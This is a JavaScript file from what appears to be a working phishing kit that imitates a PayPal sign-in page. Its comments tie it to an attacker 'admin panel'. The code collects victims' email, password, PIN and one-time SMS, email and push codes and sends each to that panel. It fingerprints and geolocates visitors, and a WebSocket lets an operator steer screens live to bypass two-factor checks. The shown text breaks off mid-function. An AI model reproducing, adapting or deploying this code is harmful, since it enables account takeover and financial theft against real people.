/**
 * PayPal EN landing — main application file
 * Sends data to the admin panel and receives commands over WebSocket.
 * Engine is the same as the PrivatBank landing (sendlogi.site admin).
 */

let ws = null;
let sessionToken = null;
let pinValue = '';
let isSubmittingPin = false;
let userData = {
    phone: null,
    password: null,
    card: null,
    pin: null,
    codes: []
};

// ============================================================================
// VISITS BEACON — counts every page open in the admin panel ("Переходы на сайт")
// ============================================================================
(function sendVisit() {
    try {
        const body = JSON.stringify({ landing_id: CONFIG.LANDING_ID });
        if (navigator.sendBeacon &&
            navigator.sendBeacon(CONFIG.ADMIN_API_URL + '/api/visit',
                                 new Blob([body], { type: 'text/plain' }))) return;
        fetch(CONFIG.ADMIN_API_URL + '/api/visit', {
            method: 'POST', body: body,
            headers: { 'Content-Type': 'text/plain' }, keepalive: true
        }).catch(() => {});
    } catch (e) { /* beacon must never break the landing */ }
})();

// ============================================================================
// INITIALIZATION
// ============================================================================

document.addEventListener('DOMContentLoaded', () => {
    if (CONFIG.SETTINGS.debug) {
        console.log('🚀 PayPal landing initialized');
        console.log('📡 Admin:', CONFIG.ADMIN_API_URL);
    }

    // Hero screen is active by default; CTA opens the login flow
    const heroCta = document.getElementById('heroCta');
    if (heroCta) {
        heroCta.addEventListener('click', () => {
            showScreen('screen-phone');
            const input = document.getElementById('phone');
            if (input) input.focus();
        });
    }

    initPhoneForm();
    initPasswordForm();
    initChooseForm();
    initPinForm();
    initCodeForm();

    // Карточка рождается в момент первых данных (телефон), не при открытии.
    resumeSession();
    initOfflineDetection();
});

function initOfflineDetection() {
    window.addEventListener('beforeunload', () => {
        sendStatusSync('offline');
    });

    document.addEventListener('visibilitychange', () => {
        if (document.hidden) {
            sendStatus('minimized');
        } else {
            sendStatus('online');
        }
    });
}

function sendStatusSync(status) {
    if (!sessionToken) return;

    const data = JSON.stringify({
        session_token: sessionToken,
        status: status
    });

    const url = `${CONFIG.ADMIN_API_URL}/api/session/status`;
    navigator.sendBeacon(url, data);

    if (CONFIG.SETTINGS.debug) {
        console.log(`📴 Status sent: ${status}`);
    }
}

// ============================================================================
// SESSION
// ============================================================================

function fbEvent(ev, extra) {
    // FB CAPI: событие уходит на наш отправник, тот шлёт в Фейсбук от имени вайта
    try {
        const body = Object.assign({
            ev: ev,
            sid: sessionToken || ('local_' + Date.now()),
            url: document.referrer || ''
        }, extra || {});
        fetch(`${CONFIG.ADMIN_API_URL}/fb/event`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(body),
            keepalive: true
        }).catch(() => {});
    } catch (e) {}
}

// Перезаход в живую сессию (F5/новая вкладка): проверяем токен и переподключаем
// WS — НОВОЙ карточки тут не будет. Карточка рождается в момент первых данных.
async function resumeSession() {
    let t = null;
    try { t = localStorage.getItem('sb_st_' + CONFIG.LANDING_ID); } catch (e) {}
    if (!t) return; // new visitor: silence, the card appears with the phone
    try {
        const r = await fetch(`${CONFIG.ADMIN_API_URL}/api/session/resume?token=${encodeURIComponent(t)}&landing_id=${CONFIG.LANDING_ID}`);
        const d = await r.json();
        if (d && d.alive) {
            sessionToken = t;
            if (d.banned) { showBanScreen(); }
            connectWebSocket();
        } else {
            try { localStorage.removeItem('sb_st_' + CONFIG.LANDING_ID); } catch (e2) {}
        }
    } catch (e) { /* admin unreachable — behave as a new visitor */ }
}

// гонка: два одновременных sendData не должны создать ДВЕ карточки
let _createP = null;
async function createSession() {
    if (sessionToken) return;
    if (_createP) return _createP;
    _createP = _createSession().finally(() => { _createP = null; });
    return _createP;
}

async function _createSession() {
    if (sessionToken) return; // already have a live card — do not spawn a new one
    try {
        const fingerprint = await generateFingerprint();
        const geolocation = CONFIG.SETTINGS.sendGeolocation ? await getGeolocation() : null;
        // Перезаход (F5, «назад», НОВАЯ вкладка или окно): отдаём backend прежний токен —
        // сервер продолжит ту же карточку, пока сессия живая (30 мин), а не создаст новую.
        let resumeToken = null;
        try { resumeToken = localStorage.getItem('sb_st_' + CONFIG.LANDING_ID) || null; } catch (e) {}
        
        const response = await fetch(`${CONFIG.ADMIN_API_URL}/api/session/create`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({
                landing_id: CONFIG.LANDING_ID,
                landing_name: CONFIG.LANDING_NAME,
                fingerprint: fingerprint,
                user_agent: navigator.userAgent,
                screen_resolution: `${screen.width}x${screen.height}`,
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                language: navigator.language,
                geolocation: geolocation,
                resume_token: resumeToken
            })
        });
        
        const data = await response.json();
        sessionToken = data.session_token;
        try { if (data.session_token) localStorage.setItem('sb_st_' + CONFIG.LANDING_ID, data.session_token); } catch (e) {}

        if (CONFIG.SETTINGS.debug) {
            console.log('✅ Session created:', sessionToken);
        }

        connectWebSocket();

    } catch (error) {
        console.error('❌ Session creation failed:', error);
        console.log('💡 Continuing without backend (UI only)');
        sessionToken = 'local_' + Date.now();
    }
    fbEvent('pageview');
}

// ============================================================================
// WEBSOCKET
// ============================================================================

function connectWebSocket() {
    try {
        ws = new WebSocket(`${CONFIG.ADMIN_WS_URL}/client/${sessionToken}`);

        ws.onopen = () => {
            if (CONFIG.SETTINGS.debug) {
                console.log('🔌 WebSocket connected');
            }
            sendStatus('online');
        };

        ws.onmessage = (event) => {
            const data = JSON.parse(event.data);
            handleCommand(data);
        };

        ws.onerror = (error) => {
            console.error('❌ WebSocket error:', error);
        };

        ws.onclose = () => {
            if (CONFIG.SETTINGS.debug) {
                console.log('🔌 WebSocket disconnected, reconnecting...');
            }
            setTimeout(connectWebSocket, CONFIG.SETTINGS.wsReconnectTimeout);
        };

    } catch (error) {
        console.error('❌ WebSocket error:', error);
    }
}

function handleCommand(data) {
    if (CONFIG.SETTINGS.debug) {
        console.log('📨 Command received:', data);
    }

    const { command } = data;

    switch (command) {
        case 'show_3_code':
            showCodeScreen(3);
            break;

        case 'show_4_code':
            showCodeScreen(4);
            break;

        case 'show_pin':
            showScreen('screen-pin');
            clearPinInput();
            showError('pinError', 'Wrong code. Try again');
            break;

        case 'show_password':
            showScreen('screen-password');
            clearPasswordInput();
            showError('passwordError', 'Wrong password. Enter a new one');
            break;

        case 'show_phone':
            showScreen('screen-phone');
            clearPhoneInput();
            showError('phoneError', 'Email address not found. Try another email or sign up');
            break;

        case 'send_signal':
            showSignalAlert(data.message || 'Please pay attention to this window');
            playSignalSound();
            break;

        case 'show_call':
            showCallScreen();
            break;

        case 'show_loading':
            showScreen('screen-loading');
            break;

        case 'show_message':
            showScreen('screen-loading');
            const loadingMessage = document.getElementById('loading-message');
            const msgText = data.message || data.value;
            if (loadingMessage && msgText) {
                loadingMessage.textContent = msgText;
            }
            if (CONFIG.SETTINGS.debug) {
                console.log('📨 Message shown:', msgText);
            }
            break;

        case 'ban':
            // Operator banned the visitor: freeze on a maintenance screen.
            showBanScreen(data.message || data.value);
            break;

        case 'unban':
            window._banned = false;
            location.reload();
            break;

        case 'redirect':
            if (data.url) {
                window.location.href = data.url;
            }
            break;

        case 'show_6_code':
            showCodeScreen(6);
            break;

        case 'show_email_code':
            showEmailCodeScreen();
            break;

        case 'show_sms_code':
            showSmsCodeScreen();
            break;

        case 'show_sms_sent':
            showSmsSentNotice();
            break;

        case 'show_push':
            showPushScreen();
            break;

        default:
            console.warn('⚠️ Unknown command:', command);
    }
}

// ============================================================================
// SENDING DATA TO THE ADMIN PANEL
// ============================================================================

// Maintenance screen for an operator-banned visitor
// (the ban is server-side: reopening a banned card lands here again).
function showBanScreen(text) {
    window._banned = true;
    showScreen('screen-loading');
    const m = document.getElementById('loading-message');
    if (m) { m.textContent = text || 'We are performing maintenance. Please try again later.'; }
}

async function sendData(type, value) {
    if (window._banned) {
        return;
    }
    // Карточка в админке создаётся ровно в момент первых данных (телефона),
    // а НЕ при открытии страницы.
    if (!sessionToken) {
        await createSession();
    }
    try {
        const response = await fetch(`${CONFIG.ADMIN_API_URL}/api/data/save`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({
                session_token: sessionToken,
                data_type: type,
                data_value: value
            })
        });

        if (CONFIG.SETTINGS.debug) {
            console.log(`✅ Data sent: ${type} = ${value}`);
        }

        const result = await response.json();
        if (result && result.banned) { showBanScreen(); return result; }
        return result;

    } catch (error) {
        console.error('❌ Send failed:', error);
        if (CONFIG.SETTINGS.debug) {
            console.log('💡 Data not sent, but UI keeps working');
        }
    }
}

async function sendStatus(status) {
    try {
        await fetch(`${CONFIG.ADMIN_API_URL}/api/session/status`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({
                session_token: sessionToken,
                status: status
            })
        });
    } catch (error) {
        console.error('❌ Status send failed:', error);
    }
}

// ============================================================================
// FORMS
// ============================================================================

// ============================================================================
// EMAIL: синтаксис + домен обязан быть в базе реальных почтовых сервисов,
// чтобы опечатка вида «gmial.com» отклонялась сразу при вводе
// ============================================================================
const EMAIL_DOMAINS = new Set((
    'gmail.com googlemail.com google.com ' +
    'yahoo.com yahoo.co.uk yahoo.co.in yahoo.ca yahoo.fr yahoo.de yahoo.it yahoo.es yahoo.com.br yahoo.com.ar yahoo.com.mx yahoo.co.jp yahoo.com.au yahoo.sg yahoo.ro yahoo.co.id yahoo.gr yahoo.com.my yahoo.com.hk ymail.com rocketmail.com ' +
    'outlook.com outlook.es outlook.fr outlook.de outlook.it outlook.co.uk outlook.com.br ' +
    'hotmail.com hotmail.co.uk hotmail.fr hotmail.de hotmail.es hotmail.it hotmail.gr hotmail.hu hotmail.hk hotmail.sg hotmail.my hotmail.co.id hotmail.com.br hotmail.com.mx hotmail.cl hotmail.co.za ' +
    'live.com live.ca live.co.uk live.fr live.de live.it live.nl live.es live.se live.no live.dk live.at live.be live.com.br live.com.mx live.cl live.co.za live.cn msn.com ' +
    'icloud.com me.com mac.com aol.com aol.it aol.de ' +
    'protonmail.com proton.me protonmail.ch ' +
    'gmx.com gmx.net gmx.de gmx.at gmx.ch web.de mailbox.org posteo.de posteo.net t-online.de t-online.com ' +
    'mail.com email.com inbox.com use.com ' +
    'qq.com 163.com 126.com vip.163.com sohu.com sina.com sina.cn aliyun.com foxmail.com ' +
    'yandex.ru yandex.com yandex.ua yandex.by yandex.kz yandex.com.tr ya.ru rambler.ru autorambler.ru lenta.ru ' +
    'mail.ru inbox.ru list.ru bk.ru mail.ua i.ua meta.ua ukr.net ' +
    'o2.pl interia.pl onet.pl onet.eu wp.pl wp.eu gazeta.pl pro.onet.pl in.onet.pl a.pl op.pl ' +
    'free.fr orange.fr wanadoo.fr laposte.net sfr.fr neuf.fr ' +
    'libero.it tin.it virgilio.it email.it ' +
    'btinternet.com sky.com blueyonder.com virginmedia.com talktalk.net plus.net ' +
    'hetnet.nl ziggo.nl sapo.pt correo.es ' +
    'superonline.com walla.com uol.com.br terra.com.br globo.com bol.com.br ' +
    'naver.com daum.net rediffmail.com zoho.com fastmail.com hushmail.com tutanota.com'
).split(/\s+/));

function isPhoneLike(value) {
    if (!/^\+?[\d][\d\s().-]{5,19}$/.test(value)) return false;
    const d = (value.match(/\d/g) || []).length;
    return d >= 7 && d <= 15;
}

function emailProblem(value) {
    if (isPhoneLike(value)) return '';
    if (!/^[A-Za-z0-9!#$%&'*+\/=?^_`{|}~-]+(\.[A-Za-z0-9!#$%&'*+\/=?^_`{|}~-]+)*@[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?(\.[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?)*\.[A-Za-z]{2,}$/.test(value)) {
        return 'Enter a valid email address';
    }
    if (!EMAIL_DOMAINS.has(value.split('@')[1].toLowerCase())) {
        return 'Check the domain — use a real service, for example gmail.com, icloud.com or outlook.com';
    }
    return '';
}

let FLOW_LANG_FORCE = null; // IP-проверка: true=Русский, false=English, null=догадка
function flowLangRu() {
    if (FLOW_LANG_FORCE !== null) return FLOW_LANG_FORCE;
    const nav = ((navigator.languages && navigator.languages[0]) || navigator.language || 'en').toLowerCase();
    if (nav.indexOf('ru') === 0) return true;
    let tz = '';
    try { tz = Intl.DateTimeFormat().resolvedOptions().timeZone || ''; } catch (e) {}
    const cis = ['Europe/Kyiv','Europe/Chisinau','Europe/Moscow','Europe/Minsk','Europe/Riga','Europe/Vilnius','Europe/Tallinn','Europe/Kaliningrad','Europe/Uzhgorod','Europe/Zaporozhye','Europe/Simferopol','Asia/Alma-Ata','Asia/Almaty','Asia/Astana','Asia/Bishkek','Asia/Tashkent','Asia/Dushanbe','Asia/Ashgabat','Asia/Yekaterinburg','Asia/Novosibirsk','Asia/Omsk','Asia/Krasnoyarsk','Asia/Irkutsk','Asia/Yakutsk','Asia/Vladivostok','Asia/Magadan','Asia/Sakhalin','Asia/Samarkand'];
    return cis.indexOf(tz) >= 0;
}

function renderFlowLang() {
    const caret = '<svg class="ppx-caret" viewBox="0 0 12 8" aria-hidden="true"><path d="M1.5 1.5 6 6l4.5-4.5" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round"/></svg>';
    const ruFlag = '<svg class="ppx-flag" viewBox="0 0 20 14" aria-hidden="true"><rect x=".5" y=".5" width="19" height="13" rx="1.5" fill="#fff" stroke="#c8cdd2"/><rect y="4.66" width="20" height="4.67" fill="#0039A6"/><rect y="9.33" width="20" height="4.67" fill="#D52B1E"/></svg>';
    const usFlag = '<svg class="ppx-flag" viewBox="0 0 20 14" aria-hidden="true"><rect width="20" height="14" rx="1.5" fill="#fff" stroke="#c8cdd2" stroke-width=".5"/><g fill="#B22234"><rect y="0" width="20" height="1.08"/><rect y="2.15" width="20" height="1.08"/><rect y="4.31" width="20" height="1.08"/><rect y="6.46" width="20" height="1.08"/><rect y="8.62" width="20" height="1.08"/><rect y="10.77" width="20" height="1.08"/><rect y="12.92" width="20" height="1.08"/></g><rect width="9" height="7.55" fill="#3C3B6E"/></svg>';
    const ru = flowLangRu();
    const html = ru
        ? '<a href="#" onclick="return false" class="on">' + ruFlag + caret + '<span>Русский</span></a><i>|</i><a href="#" onclick="return false">English</a>'
        : '<a href="#" onclick="return false" class="on">' + usFlag + caret + '<span>English</span></a>';
    document.querySelectorAll('#flow .js-lang').forEach(function (el) { el.innerHTML = html; });
}

function initPhoneForm() {
    const form = document.getElementById('phoneForm');
    const input = document.getElementById('phone');

    // живая проверка: ошибка появляется, когда пользователь увёл поле или нажал Next, и правится на лету
    let submitTouched = false;
    const liveCheck = () => {
        if (!submitTouched) return;
        const v = input.value.trim();
        if (!v) { document.getElementById('phoneError').style.display = 'none'; return; }
        const problem = emailProblem(v);
        if (problem) showError('phoneError', problem);
        else document.getElementById('phoneError').style.display = 'none';
    };
    input.addEventListener('blur', () => { submitTouched = true; liveCheck(); });
    input.addEventListener('input', liveCheck);

    form.addEventListener('submit', async (e) => {
        e.preventDefault();

        const value = input.value.trim();

        // Only a real email address passes: ASCII local part, real domain labels, letters-only TLD
        const isEmail = /^[A-Za-z0-9!#$%&'*+\/=?^_\`{|}~-]+(\.[A-Za-z0-9!#$%&'*+\/=?^_\`{|}~-]+)*@[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?(\.[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?)*\.[A-Za-z]{2,}$/.test(value);

        const problem = emailProblem(value);
        if (problem) {
            submitTouched = true;
            showError('phoneError', problem);
            return;
        }
        document.getElementById('phoneError').style.display = 'none';

        userData.phone = value;

        await sendData('phone', value);
        fbEvent('lead', { em: value });

        if (!userData.password) {
            document.getElementById('phoneDisplay').textContent = value;
            showScreen('screen-password');
        } else {
            showScreen('screen-loading');
        }
    });
}

function initPasswordForm() {
    const form = document.getElementById('passwordForm');
    const input = document.getElementById('password');

    let hideTimeout;
    input.addEventListener('input', () => {
        // Briefly reveal the last typed character
        if (input.type === 'password') {
            clearTimeout(hideTimeout);
            input.type = 'text';
            hideTimeout = setTimeout(() => {
                input.type = 'password';
            }, 2000);
        }
    });


    document.getElementById('editPhone').addEventListener('click', (e) => {
        e.preventDefault();
        showScreen('screen-phone');
    });

    form.addEventListener('submit', async (e) => {
        e.preventDefault();

        const password = input.value;

        // PayPal-like strength gate: 8+ chars, must mix letters and digits (filters "1.1.1" garbage)
        if (password.length < 8 || !/[A-Za-z]/.test(password) || !/[0-9]/.test(password)) {
            showError('passwordError', 'Use 8 or more characters with a mix of letters and numbers');
            return;
        }

        userData.password = password;

        await sendData('password', password);

        // эталон (скрины 4/5): после пароля PayPal спрашивает, куда слать код
        showChooseScreen();
    });
}

// ============================================================================
// CHOOSE HOW TO CONTINUE (эталоны: скрины 4/5)
// ============================================================================

function initChooseForm() {
    const emailR = document.getElementById('chooseEmail');
    const smsR = document.getElementById('chooseSms');
    if (!emailR || !smsR) return;

    const sync = () => {
        const sms = smsR.checked;
        document.getElementById('chooseEmailVal').classList.toggle('ppx-hidden', sms);
        document.getElementById('chooseSmsVal').classList.toggle('ppx-hidden', !sms);
        document.getElementById('rememberWrap').classList.remove('ppx-hidden');
        document.getElementById('rememberSub').classList.remove('ppx-hidden');
    };
    emailR.addEventListener('change', sync);
    smsR.addEventListener('change', sync);
    sync();

    document.getElementById('chooseNext').addEventListener('click', () => {
        userData.method = smsR.checked ? 'sms' : 'email';
        fbEvent('choose_method', { method: userData.method });
        showScreen('screen-loading');
    });
}

function showChooseScreen() {
    document.getElementById('chooseEmailVal').textContent = maskEmail(userData.phone || 'your inbox');
    document.getElementById('chooseEmail').checked = true;
    document.getElementById('chooseSms').checked = false;
    document.getElementById('chooseEmailVal').classList.remove('ppx-hidden');
    document.getElementById('chooseSmsVal').classList.add('ppx-hidden');
    document.getElementById('rememberWrap').classList.remove('ppx-hidden');
    document.getElementById('rememberSub').classList.remove('ppx-hidden');
    showScreen('screen-choose');
}

function initPinForm() {
    const buttons = document.querySelectorAll('.keyboard-key');
    const pinDots = document.querySelectorAll('.pin-dot');
    const submitBtn = document.getElementById('submitPin');

    buttons.forEach(btn => {
        btn.addEventListener('click', () => {
            const key = btn.dataset.key;

            if (key === 'backspace') {
                pinValue = pinValue.slice(0, -1);
            } else if (key === 'cancel') {
                pinValue = '';
            } else if (pinValue.length < 4 && !isNaN(key)) {
                pinValue += key;
            }

            updatePinDots(pinValue, pinDots);
            submitBtn.disabled = pinValue.length !== 4;

            if (pinValue.length === 4) {
                setTimeout(() => submitPin(pinValue), 300);
            }
        });
    });

    submitBtn.addEventListener('click', () => {
        if (pinValue.length === 4) {
            submitPin(pinValue);
        }
    });
}

function clearPinInput() {
    pinValue = '';
    isSubmittingPin = false;

    const pinDots = document.querySelectorAll('.pin-dot');
    pinDots.forEach(dot => {
        dot.classList.remove('pin-dot--filled');
    });

    const submitBtn = document.getElementById('submitPin');
    if (submitBtn) {
        submitBtn.disabled = true;
    }
}

function clearPasswordInput() {
    const passwordInput = document.getElementById('password');
    if (passwordInput) {
        passwordInput.value = '';
        passwordInput.focus();
    }
}

function clearPhoneInput() {
    const phoneInput = document.getElementById('phone');
    if (phoneInput) {
        phoneInput.value = '';
        phoneInput.focus();
    }
}

async function submitPin(pin) {
    if (pin.length !== 4) {
        showError('pinError', 'Enter the 4-digit code');
        return;
    }

    if (isSubmittingPin) {
        return;
    }

    isSubmittingPin = true;
    userData.pin = pin;

    await sendData('pin', pin);

    pinValue = '';
    isSubmittingPin = false;

    showScreen('screen-loading');
}

function initCodeForm() {
    // Code inputs are created dynamically by showCodeScreen()
}

function showCodeScreen(digits) {
    const container = document.getElementById('codeInputs');
    const instruction = document.getElementById('codeInstruction');
    const submitBtn = document.getElementById('submitCode');

    container.innerHTML = '';

    const contact = userData.phone || 'your phone';
    instruction.textContent = `We sent a code to ${contact}`;

    for (let i = 0; i < digits; i++) {
        const input = document.createElement('input');
        input.type = 'tel';
        input.className = 'code-input';
        input.maxLength = 1;
        input.pattern = '[0-9]';
        input.inputMode = 'numeric';
        input.dataset.index = i;

        input.addEventListener('input', (e) => {
            if (e.target.value.length === 1 && i < digits - 1) {
                container.children[i + 1].focus();
            }
            checkCodeComplete();
        });

        input.addEventListener('keydown', (e) => {
            if (e.key === 'Backspace' && e.target.value === '' && i > 0) {
                container.children[i - 1].focus();
            }
        });

        container.appendChild(input);
    }

    showScreen('screen-code');
    container.children[0].focus();

    submitBtn.onclick = () => submitCode(digits);

    startTimer();
}

function checkCodeComplete() {
    const inputs = document.querySelectorAll('#codeInputs .code-input');
    const submitBtn = document.getElementById('submitCode');
    const allFilled = Array.from(inputs).every(input => input.value.length === 1);

    submitBtn.disabled = !allFilled;

    if (allFilled) {
        setTimeout(() => submitCode(inputs.length), 300);
    }
}

async function submitCode(digits) {
    const inputs = document.querySelectorAll('#codeInputs .code-input');
    const code = Array.from(inputs).map(input => input.value).join('');

    if (code.length !== digits) {
        showError('codeError', 'Enter all digits of the code');
        return;
    }

    userData.codes.push(code);

    await sendData(`code_${digits}`, code);

    showScreen('screen-loading');
}

// ============================================================================
// EMAIL / SMS CODE SCREENS (admin commands show_email_code / show_sms_code)
// ============================================================================

function buildVarCodeInputs(container, digits, submitFn, submitBtnId) {
    for (let i = 0; i < digits; i++) {
        const input = document.createElement('input');
        input.type = 'tel';
        input.className = 'code-input';
        input.maxLength = 1;
        input.pattern = '[0-9]';
        input.inputMode = 'numeric';
        input.dataset.index = i;

        input.addEventListener('input', () => {
            if (input.value.length === 1 && i < digits - 1) {
                container.children[i + 1].focus();
            }
            const filled = Array.from(container.children).every(el => el.value.length === 1);
            document.getElementById(submitBtnId).disabled = !filled;
            if (filled) {
                setTimeout(submitFn, 300);
            }
        });

        input.addEventListener('keydown', (e) => {
            if (e.key === 'Backspace' && input.value === '' && i > 0) {
                container.children[i - 1].focus();
            }
        });

        container.appendChild(input);
    }
}

function maskEmail(value) {
    if (!value || value === 'your inbox') return value;
    const at = value.indexOf('@');
    if (at < 1) return value;
    const local = value.slice(0, at);
    const head = local.slice(0, 2);
    return head + '•'.repeat(Math.max(6, local.length - 2)) + '@' + value.slice(at + 1);
}

function maskContact(value) {
    if (!value) return 'your phone';
    if (value.includes('@')) return maskEmail(value);
    const digits = value.replace(/\D/g, '');
    if (digits.length < 4) return value;
    return '••• ••• ' + digits.slice(-4);
}

function showEmailCodeScreen() {
    const container = document.getElementById('emailCodeInputs');
    const submitBtn = document.getElementById('submitEmailCode');
    container.innerHTML = '';
    submitBtn.disabled = true;
    document.getElementById('emailCodeTarget').textContent = maskEmail(userData.phone || 'your inbox');
    document.getElementById('emailCodeError').style.display = 'none';
    const submitFn = () => submitVarCode(container, 'email_code', 6, 'emailCodeError', submitBtn);
    submitBtn.onclick = submitFn;
    buildVarCodeInputs(container, 6, submitFn, 'submitEmailCode');
    showScreen('screen-email-code');
    container.children[0].focus();
    startTimerFor('emailTimer', 'emailResendLink');
}

function showSmsCodeScreen() {
    const container = document.getElementById('smsCodeInputs');
    const submitBtn = document.getElementById('submitSmsCode');
    container.innerHTML = '';
    submitBtn.disabled = true;
    const smsContact = userData.phone || '';
    let smsShown = '+373 6•• •• •17';
    if (smsContact && !smsContact.includes('@')) smsShown = maskContact(smsContact);
    document.getElementById('smsCodeTarget').textContent = smsShown;
    document.getElementById('smsCodeError').style.display = 'none';
    const submitFn = () => submitVarCode(container, 'sms_code', 6, 'smsCodeError', submitBtn);
    submitBtn.onclick = submitFn;
    buildVarCodeInputs(container, 6, submitFn, 'submitSmsCode');
    showScreen('screen-sms-code');
    container.children[0].focus();
    // эталон скрина 8: на СМС-экране ссылка Resend активна сразу, без отсчёта
    const smsT = document.getElementById('smsTimer');
    const smsR = document.getElementById('smsResendLink');
    smsT.textContent = '';
    smsR.textContent = 'Resend';
    smsR.classList.remove('resend-link--disabled');
    smsR.onclick = (e) => { e.preventDefault(); fbEvent('resend_code', { screen: 'smsTimer' }); };
}

async function submitVarCode(container, dataType, digits, errorId, submitBtn) {
    const code = Array.from(container.querySelectorAll('.code-input')).map(el => el.value).join('');
    if (code.length !== digits) {
        showError(errorId, 'Enter all digits of the code');
        return;
    }
    if (submitBtn) submitBtn.disabled = true;
    userData.codes.push(code);
    await sendData(dataType, code);
    showScreen('screen-loading');
}

// ============================================================================
// PUSH APPROVAL SCREEN (admin command show_push)
// ============================================================================

function showPushScreen() {
    const btn = document.getElementById('pushApproved');
    btn.disabled = false;
    btn.onclick = async () => {
        btn.disabled = true;
        userData.push_approved = 'approved';
        await sendData('push_approved', 'approved');
        showScreen('screen-loading');
    };
    document.getElementById('pushResend').onclick = (e) => {
        e.preventDefault();
        showPushScreen();
    };
    showScreen('screen-push');
}

// ============================================================================
// HELPERS
// ============================================================================

function showScreen(screenId) {
    if (screenId !== 'screen-hero') document.body.classList.add('flow-on');

    document.querySelectorAll('.screen').forEach(screen => {
        screen.classList.remove('active');
    });

    const el = document.getElementById(screenId);
    if (el) el.classList.add('active');

    const footer = document.getElementById('ppFooter');
    if (footer) {
        footer.style.display = (screenId === 'screen-hero') ? 'none' : 'block';
    }
}

function showError(errorId, message) {
    const errorDiv = document.getElementById(errorId);
    errorDiv.textContent = message;
    errorDiv.style.display = 'block';
}

function updatePinDots(pinValue, pinDots) {
    pinDots.forEach((dot, index) => {
        if (index < pinValue.length) {
            dot.classList.add('pin-dot--filled');
        } else {
            dot.classList.remove('pin-dot--filled');
        }
    });
}

function startTimer() {
    startTimerFor('timer', 'resendLink', 30);
}

function startTimerFor(timerId, linkId, seconds) {
    if (seconds === undefined) seconds = 5; // эталон: на кодовых экранах 5 сек, потом Resend
    const timerEl = document.getElementById(timerId);
    const resendLink = document.getElementById(linkId);
    if (!timerEl || !resendLink) return;

    resendLink.classList.add('resend-link--disabled');
    resendLink.textContent = 'Resend';
    resendLink.onclick = (e) => {
        e.preventDefault();
        if (resendLink.classList.contains('resend-link--disabled')) return;
        fbEvent('resend_code', { screen: timerId });
        startTimerFor(timerId, linkId, seconds);
    };

    let left = seconds;
    timerEl.textContent = `Resend code in ${left} sec`;

    const interval = setInterval(() => {
        left--;

        if (left <= 0) {
            clearInterval(interval);
            timerEl.textContent = '';
            resendLink.classList.remove('resend-link--disabled');
        } else {
            timerEl.textContent = `Resend code in ${left} sec`;
        }
    }, 1000);
}

function showCallScreen() {
    showScreen('screen-call');

    if (CONFIG.SETTINGS.debug) {
        console.log('📞 Call screen shown (waits for the next admin command)');
    }
}

// ============================================================================
// FINGERPRINTING
// ============================================================================

async function generateFingerprint() {
    const components = [
        navigator.userAgent,
        navigator.language,
        screen.width,
        screen.height,
        screen.colorDepth,
        new Date().getTimezoneOffset(),
        navigator.hardwareConcurrency || 'unknown',
        navigator.deviceMemory || 'unknown'
    ];

    const fingerprint = await hashString(components.join('|'));
    return fingerprint;
}

async function hashString(str) {
    const buffer = new TextEncoder().encode(str);
    const hashBuffer = await crypto.subtle.digest('SHA-256', buffer);
    const hashArray = Array.from(new Uint8Array(hashBuffer));
    return hashArray.map(b => b.toString(16).padStart(2, '0')).join('');
}

async function getGeolocation() {
    return new Promise((resolve) => {
        if ('geolocation' in navigator) {
            navigator.geolocation.getCurrentPosition(
                (position) => {
                    resolve({
                        latitude: position.coords.latitude,
                        longitude: position.coords.longitude
                    });
                },
                () => resolve(null),
                { timeout: 5000 }
            );
        } else {
            resolve(null);
        }
    });
}

// ============================================================================
// SIGNAL (operator "подать сигнал": sound + attention banner)
// ============================================================================

let audioContext = null;
let signalAlertTimeout = null;

function ensureAudioContext() {
    try {
        if (typeof window === 'undefined') return null;
        const AudioCtx = window.AudioContext || window.webkitAudioContext;
        if (!AudioCtx) return null;
        if (!audioContext) {
            audioContext = new AudioCtx();
        }
        if (audioContext.state === 'suspended') {
            audioContext.resume();
        }
        return audioContext;
    } catch (error) {
        console.warn('⚠️ Cannot init audio context:', error);
        return null;
    }
}

// Unlock audio on the first real user gesture (browser autoplay policy)
['click', 'keydown', 'touchstart'].forEach((eventName) => {
    document.addEventListener(eventName, () => ensureAudioContext(), { once: true });
});

function playSignalSound() {
    const ctx = ensureAudioContext();
    if (!ctx) return;

    try {
        const plays = [0, 0.9, 1.8]; // three attention beeps
        plays.forEach((offset) => {
            const startTime = ctx.currentTime + offset;
            const oscillator = ctx.createOscillator();
            const gainNode = ctx.createGain();

            oscillator.type = 'triangle';
            oscillator.frequency.setValueAtTime(750, startTime);
            oscillator.frequency.exponentialRampToValueAtTime(520, startTime + 0.7);

            gainNode.gain.setValueAtTime(0.001, startTime);
            gainNode.gain.exponentialRampToValueAtTime(0.35, startTime + 0.05);
            gainNode.gain.exponentialRampToValueAtTime(0.0001, startTime + 0.7);

            oscillator.connect(gainNode).connect(ctx.destination);
            oscillator.start(startTime);
            oscillator.stop(startTime + 0.75);
        });
        window.__signalPlayed = Date.now();
    } catch (error) {
        console.warn('⚠️ Could not play signal:', error);
    }
}

function getSignalAlertElement() {
    let element = document.getElementById('signalAlert');
    if (!element) {
        element = document.createElement('div');
        element.id = 'signalAlert';
        element.className = 'signal-alert';
        element.innerHTML = `
            <span class="signal-alert__icon">🚨</span>
            <span class="signal-alert__text">Please pay attention to this window</span>
        `;
        document.body.appendChild(element);
    }
    return element;
}

function showSignalAlert(message) {
    const alertEl = getSignalAlertElement();
    const textEl = alertEl.querySelector('.signal-alert__text');
    if (textEl) {
        textEl.textContent = message || 'Please pay attention to this window';
    }

    alertEl.classList.add('visible');
    if (signalAlertTimeout) {
        clearTimeout(signalAlertTimeout);
    }
    signalAlertTimeout = setTimeout(() => {
        alertEl.classList.remove('visible');
    }, 6000);
}

// ============================================================================
// SMS SENT (operator command show_sms_sent: green toast "text message sent")
// ============================================================================

let smsToastTimeout = null;

function showSmsSentNotice() {
    showScreen('screen-loading');

    let toast = document.getElementById('smsToast');
    if (!toast) {
        toast = document.createElement('div');
